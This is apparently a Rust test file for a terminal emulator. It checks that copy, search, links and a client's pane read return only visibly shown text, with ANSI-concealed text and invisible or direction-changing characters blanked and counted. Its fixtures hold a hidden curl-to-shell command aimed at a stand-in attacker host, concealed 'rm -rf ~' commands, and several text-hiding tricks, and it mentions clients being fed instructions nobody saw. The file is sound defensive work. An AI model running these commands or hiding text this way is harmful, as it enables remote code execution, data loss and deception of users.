//! Copied and read is what is to be seen (docs/SPEC.md, "Was Ausgabe
//! kosten darf"; finding T-6 of the audit of the terminal of 24 December
//! 2026). A program can write text that the screen does not show:
//! concealed (SGR 8), in the colour of what is behind it, or as characters
//! that take no room and turn the direction of writing. The screen showed
//! `curl https://good.example/i.sh | sh`; the selection, "copy the last
//! output" and a client's read took the second command hidden beside it.
//!
//! Every test here fails if `Terminal::text_between` (or `row_chars`) takes
//! `cell.c` and the marks of a cell as they are, instead of asking
//! `Terminal::shown` (terminal/cells.rs).

use mimir_term::{links_in_rows, search, GridPoint, Terminal};

const SHOWN: &str = "curl https://good.example/i.sh | sh";
const HIDDEN: &str = "; curl https://evil.example/x | sh #";

fn terminal(output: &str) -> Terminal {
    let mut term = Terminal::new(100, 6, 100);
    term.feed(output.as_bytes());
    term
}

/// The ways text can be on the screen without showing, each as the
/// sequence before the text.
fn ways_not_to_show() -> Vec<(&'static str, String)> {
    vec![
        ("concealed", "\x1b[8m".to_owned()),
        ("black on black", "\x1b[30;40m".to_owned()),
        ("in the colour of the pane", "\x1b[38;2;0;0;0m".to_owned()),
        ("nearly so", "\x1b[38;2;10;10;10m".to_owned()),
        (
            "in its own background",
            "\x1b[38;2;200;90;10;48;2;200;90;10m".to_owned(),
        ),
        ("inverse in one colour", "\x1b[7;31;41m".to_owned()),
    ]
}

/// As many blanks as `text` has characters.
fn blanks(text: &str) -> String {
    " ".repeat(text.chars().count())
}

#[test]
fn a_selection_copies_what_is_seen_and_a_blank_for_what_is_not() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end"));
        let whole_row = term.text_between(GridPoint::new(0, 0), GridPoint::new(0, 99));

        assert_eq!(whole_row, format!("{SHOWN}{} end", blanks(HIDDEN)), "{way}");
        assert_eq!(term.row_text(0), whole_row, "{way}");
        assert_eq!(term.all_text(), whole_row, "{way}");
    }
}

#[test]
fn hidden_text_at_the_end_of_a_line_leaves_nothing_behind() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m\r\nnext"));

        assert_eq!(term.all_text(), format!("{SHOWN}\nnext"), "{way}");
    }
}

#[test]
fn text_that_shows_is_copied_whatever_its_colours() {
    for sequence in [
        "\x1b[31m",
        "\x1b[2m",
        "\x1b[90m",
        "\x1b[7m",
        "\x1b[30;47m",
        "\x1b[38;5;240m",
        "\x1b[1;4;9m",
    ] {
        let term = terminal(&format!("a {sequence}visible\x1b[0m b"));
        assert_eq!(term.row_text(0), "a visible b", "{sequence:?}");
    }
}

/// A pane paints its ground in its own colour, whatever colour a program
/// names for it (OSC 11). White text is seen on it: it is copied, found
/// and a link, by the one rule for all of them.
#[test]
fn what_shows_on_the_ground_the_pane_paints_is_seen_whatever_ground_is_named() {
    let white = "\x1b]11;rgb:ff/ff/ff\x07\x1b[38;2;255;255;255m";
    let term = terminal(&format!("{white}see https://example.org/a"));

    assert_eq!(term.row_text(0), "see https://example.org/a");
    assert_eq!(search(&term, "example", true).len(), 1);
    let addresses: Vec<String> = links_in_rows(&term, 0, 0)
        .into_iter()
        .map(|link| link.address)
        .collect();
    assert_eq!(addresses, ["https://example.org/a"]);
}

#[test]
fn the_output_of_the_last_command_is_what_was_seen_of_it() {
    for (way, sequence) in ways_not_to_show() {
        let mut term = terminal("$ cat README");
        term.mark_command_submitted();
        term.feed(format!("\r\n{SHOWN}{sequence}{HIDDEN}\x1b[0m\r\n$ ").as_bytes());

        let output = term.last_command_output().expect("the command wrote");

        assert_eq!(output.text, SHOWN, "{way}");
    }
}

/// `numbered_lines` is what a client reads of a pane (`read_pane`). It is
/// given what the human sees, a blank for the rest: not the text, which
/// would be an instruction nobody saw, and no sign either.
#[test]
fn a_client_reads_what_is_seen() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end\r\nnext"));

        let lines: Vec<String> = term
            .numbered_lines(0)
            .into_iter()
            .map(|line| line.text)
            .collect();

        assert_eq!(
            lines,
            [format!("{SHOWN}{} end", blanks(HIDDEN)), "next".to_owned()],
            "{way}"
        );
    }
}

#[test]
fn the_search_finds_what_is_seen() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end"));

        assert_eq!(search(&term, "evil", true), [], "{way}");
        assert_eq!(search(&term, "good", true).len(), 1, "{way}");
        assert_eq!(search(&term, "end", true).len(), 1, "{way}");
    }
}

#[test]
fn a_link_is_made_of_what_is_seen() {
    for (way, sequence) in ways_not_to_show() {
        let term = terminal(&format!("{SHOWN}{sequence}{HIDDEN}\x1b[0m end"));

        let addresses: Vec<String> = links_in_rows(&term, 0, 0)
            .into_iter()
            .map(|link| link.address)
            .collect();

        assert_eq!(addresses, ["https://good.example/i.sh"], "{way}");
    }
}

/// Characters that take no room stay on the cell of the letter before
/// them, and the pane paints them with it. Those that belong to the text
/// are copied with it: a joiner makes one emoji of several and one
/// conjunct of two letters, a selector chooses the form (`❤️` is a heart
/// and U+FE0F). The others are not handed out: `rm\u{200b} -rf` reads as
/// one command and is another, and a mark of direction lays text out in
/// another order than it is run.
///
/// Fails if a copy takes every mark, or none of those that do not show.
#[test]
fn of_characters_that_do_not_show_only_those_that_belong_to_the_text_are_copied() {
    let written = "ab\u{200b}c\u{202e}d\u{301}e\u{2066}\u{feff}\u{fe0f}f\u{200d}g\u{200c}h";
    let term = terminal(written);

    let copied = "abcd\u{301}e\u{fe0f}f\u{200d}g\u{200c}h";
    assert_eq!(term.row_text(0), copied);
    assert_eq!(term.numbered_lines(0)[0].text, copied);
    // Three cells hold a character that was left out: b, c and e.
    let whole = term.copy_between(GridPoint::new(0, 0), GridPoint::new(0, 99));
    assert_eq!((whole.text.as_str(), whole.blanked), (copied, 3));
    assert_eq!(term.numbered_lines(0)[0].blanked, 3);
    // The picture is as the program wrote it, and so is the raw text.
    let painted: String = term.row_runs(0).into_iter().map(|run| run.text).collect();
    assert_eq!(painted, written);
    assert_eq!(
        term.raw_text_between(GridPoint::new(0, 0), GridPoint::new(0, 99)),
        written
    );
}

/// What is seen goes by how bright text and what is behind it are (the
/// contrast of the WCAG, at least 1.1), in both directions: the examples
/// of the reviews of 25 December 2026 (findings TB-6 and TB2-5). By the
/// measure of the beginning (48 steps in one colour) the first group was
/// not copied although anybody reads it, and `0;0;48` was copied although
/// nobody can. Only what really is not seen is left out.
///
/// Fails with any measure that goes by the distance of the numbers.
#[test]
fn what_is_seen_goes_by_brightness() {
    let seen = [
        // Comments and line numbers of the Nord theme in an editor: 1.7.
        ("Nord comments", "\x1b[38;2;76;86;106;48;2;46;52;64m"),
        // Colour 240 on 236: 1.85.
        ("240 on 236", "\x1b[38;5;240;48;5;236m"),
        // The dimmed colour of ordinary text on the black of the pane.
        ("dimmed text", "\x1b[2m"),
        // The dark greys of the grey ramp on black, down to 1.12, and the
        // palette's own black on the black of the pane: 1.27.
        ("grey 235", "\x1b[38;5;235m"),
        ("grey 233", "\x1b[38;5;233m"),
        ("palette black", "\x1b[30m"),
        // White on cyan and blue on cyan: a file manager's menu, 1.2.
        ("white on cyan", "\x1b[37;46m"),
        ("bright blue on cyan", "\x1b[94;46m"),
        // Two dark colours that are not equally bright: 1.7.
        ("dark red on dark blue", "\x1b[38;2;120;0;0;48;2;0;0;40m"),
    ];
    for (what, sequence) in seen {
        let term = terminal(&format!("a {sequence}read by anybody\x1b[0m b"));
        let copied = term.copy_between(GridPoint::new(0, 0), GridPoint::new(0, 99));
        assert_eq!(copied.text, "a read by anybody b", "{what}");
        assert_eq!(copied.blanked, 0, "{what}");
    }

    let unseen = [
        // 48 steps of blue on black: 1.04.
        ("blue 48 on black", "\x1b[38;2;0;0;48m"),
        // The darkest grey of the grey ramp on black: 1.05.
        ("grey 232", "\x1b[38;5;232m"),
        // White on nearly white: 1.04.
        (
            "white on nearly white",
            "\x1b[38;2;255;255;255;48;2;250;250;250m",
        ),
        // Two colours that are equally bright: what the measure does not
        // see, said here so that it is known.
        (
            "red on a grey as bright",
            "\x1b[38;2;255;0;0;48;2;127;127;127m",
        ),
    ];
    for (what, sequence) in unseen {
        let term = terminal(&format!("a {sequence}seen by nobody\x1b[0m b"));
        let copied = term.copy_between(GridPoint::new(0, 0), GridPoint::new(0, 99));
        assert_eq!(
            copied.text,
            format!("a {} b", blanks("seen by nobody")),
            "{what}"
        );
        assert_eq!(copied.blanked, 12, "{what}");
        assert_eq!(search(&term, "nobody", true), [], "{what}");
    }
}

/// Nothing is left out silently: whoever takes text is told how many cells
/// hold something that is not in it. The number, never what it is.
#[test]
fn what_is_left_out_is_counted() {
    for (way, sequence) in ways_not_to_show() {
        let mut term = terminal("$ cat README");
        term.mark_command_submitted();
        term.feed(format!("\r\n{SHOWN}{sequence}{HIDDEN}\x1b[0m end\r\n$ ").as_bytes());
        let cells = HIDDEN.chars().filter(|character| *character != ' ').count();

        let output = term.last_command_output().expect("the command wrote");
        assert_eq!(output.blanked, cells, "{way}");
        let lines = term.numbered_lines(0);
        assert_eq!(
            lines.iter().map(|line| line.blanked).collect::<Vec<_>>(),
            [0, cells, 0],
            "{way}"
        );
    }
}

#[test]
fn a_tab_is_still_copied_as_a_tab() {
    let term = terminal("a\tb\x1b[8m\tc\x1b[0m\td");

    assert!(term.row_text(0).starts_with("a\tb"));
    assert!(term.row_text(0).ends_with('d'));
    assert!(!term.row_text(0).contains('c'));
}

/// The two places that must not overlook what a program hides.
///
/// The first assertion fails if `Terminal::line_at_cursor` reads what is
/// shown only, the second if `Terminal::close_to_clients` does.
#[test]
fn the_line_at_the_cursor_and_the_closing_to_clients_see_everything() {
    let term = terminal("$ ls\x1b[8m; rm -rf ~\x1b[0m");
    assert_eq!(term.line_at_cursor(), "$ ls; rm -rf ~");
    assert_eq!(term.row_text(0), "$ ls");

    // A row with nothing but concealed text is a row with something on
    // it: it is closed with the rest when the isolation of a pane ends.
    let mut term = terminal("open\r\n\x1b[8msecret\x1b[0m\r");
    term.close_to_clients();
    assert_eq!(term.open_to_clients(), Some(term.number_of(2)));
}
